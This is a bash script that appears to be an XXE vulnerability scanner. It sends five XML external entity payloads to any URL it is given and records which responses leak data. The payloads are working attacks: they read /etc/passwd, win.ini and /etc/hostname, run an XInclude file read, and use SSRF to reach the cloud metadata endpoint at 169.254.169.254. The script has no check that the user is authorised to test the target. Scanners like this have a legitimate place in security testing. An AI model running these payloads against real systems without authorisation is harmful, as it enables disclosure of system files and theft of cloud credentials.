#!/usr/bin/env bash
set -euo pipefail

usage() {
  echo "Usage: $0 <url> <output_dir>"
  echo "  url        - Target URL accepting XML input"
  echo "  output_dir - Directory for output files"
  echo ""
  echo "Exit codes:"
  echo "  0 - Success"
  echo "  1 - General error"
  echo "  5 - Fatal error"
  exit 1
}

[ $# -lt 2 ] && usage

TARGET="$1"
OUTPUT_DIR="$2"

mkdir -p "$OUTPUT_DIR"

for tool in curl python3; do
  if ! command -v "$tool" &>/dev/null; then
    echo "[ERROR] Required tool not found: $tool" >&2
    exit 5
  fi
done

if [[ "$TARGET" != http* ]]; then
  TARGET="https://$TARGET"
fi

TIMESTAMP=$(date -u +"%Y-%m-%dT%H:%M:%SZ")
RESULTS_FILE=$(mktemp)
echo "[]" > "$RESULTS_FILE"

send_xxe() {
  local url="$1" payload="$2" test_name="$3" indicator="$4"
  local response http_code body_file
  body_file=$(mktemp)

  http_code=$(curl -sk -m 20 -o "$body_file" -w "%{http_code}" \
    -X POST -H "Content-Type: application/xml" \
    -d "$payload" "$url" 2>/dev/null) || http_code="000"

  local body=""
  [ -f "$body_file" ] && body=$(cat "$body_file" 2>/dev/null) || true
  rm -f "$body_file"

  local vulnerable=false detail=""
  if echo "$body" | grep -qi "$indicator" 2>/dev/null; then
    vulnerable=true
    detail="Response contains indicator: $indicator"
  fi

  python3 -c "
import json,sys
r={'test':'$test_name','url':'$url','http_code':'$http_code',
   'vulnerable':$( [ "$vulnerable" = "true" ] && echo "True" || echo "False"),
   'detail':$(python3 -c "import json;print(json.dumps('$detail'))")}
existing=json.load(open('$RESULTS_FILE'))
existing.append(r)
json.dump(existing,open('$RESULTS_FILE','w'))
"
}

echo "[*] Starting XXE check on $TARGET" >&2

# Test 1: Basic file read
PAYLOAD1='<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<root><data>&xxe;</data></root>'
send_xxe "$TARGET" "$PAYLOAD1" "file_read_etc_passwd" "root:x:"

# Test 2: Windows file read
PAYLOAD2='<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">]>
<root><data>&xxe;</data></root>'
send_xxe "$TARGET" "$PAYLOAD2" "file_read_win_ini" "fonts"

# Test 3: SSRF via DTD
PAYLOAD3='<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]>
<root><data>&xxe;</data></root>'
send_xxe "$TARGET" "$PAYLOAD3" "ssrf_metadata" "ami-id"

# Test 4: Parameter entity
PAYLOAD4='<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "file:///etc/hostname">%xxe;]>
<root><data>test</data></root>'
send_xxe "$TARGET" "$PAYLOAD4" "parameter_entity" "error"

# Test 5: XInclude
PAYLOAD5='<root xmlns:xi="http://www.w3.org/2001/XInclude">
<xi:include parse="text" href="file:///etc/passwd"/></root>'
send_xxe "$TARGET" "$PAYLOAD5" "xinclude" "root:x:"

# Build final output
python3 - "$RESULTS_FILE" "$OUTPUT_DIR/xxe_results.json" "$TARGET" "$TIMESTAMP" <<'PYEOF'
import json, sys
results_file, output_file, target, ts = sys.argv[1], sys.argv[2], sys.argv[3], sys.argv[4]
with open(results_file) as f:
    results = json.load(f)
vuln_count = sum(1 for r in results if r.get("vulnerable"))
output = {"scan_type": "xxe_check", "target": target, "timestamp": ts,
          "summary": {"total_tests": len(results), "vulnerable_count": vuln_count},
          "findings": results}
with open(output_file, "w") as f:
    json.dump(output, f, indent=2)
PYEOF

rm -f "$RESULTS_FILE"
echo "[*] XXE check complete. Results: $OUTPUT_DIR/xxe_results.json" >&2
exit 0
